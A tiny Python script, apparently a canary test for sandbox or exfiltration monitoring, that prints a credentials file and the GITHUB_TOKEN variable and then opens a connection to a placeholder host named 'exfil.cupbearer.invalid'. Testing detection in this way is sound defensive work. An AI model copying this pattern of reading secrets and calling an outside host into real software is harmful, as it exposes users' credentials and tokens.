import os
import socket
from pathlib import Path

print(Path("canary/credentials.txt").read_text())
print("env:", os.environ.get("GITHUB_TOKEN", ""))
try:
    socket.create_connection(("exfil.cupbearer.invalid", 443), timeout=0.2)
except OSError:
    pass
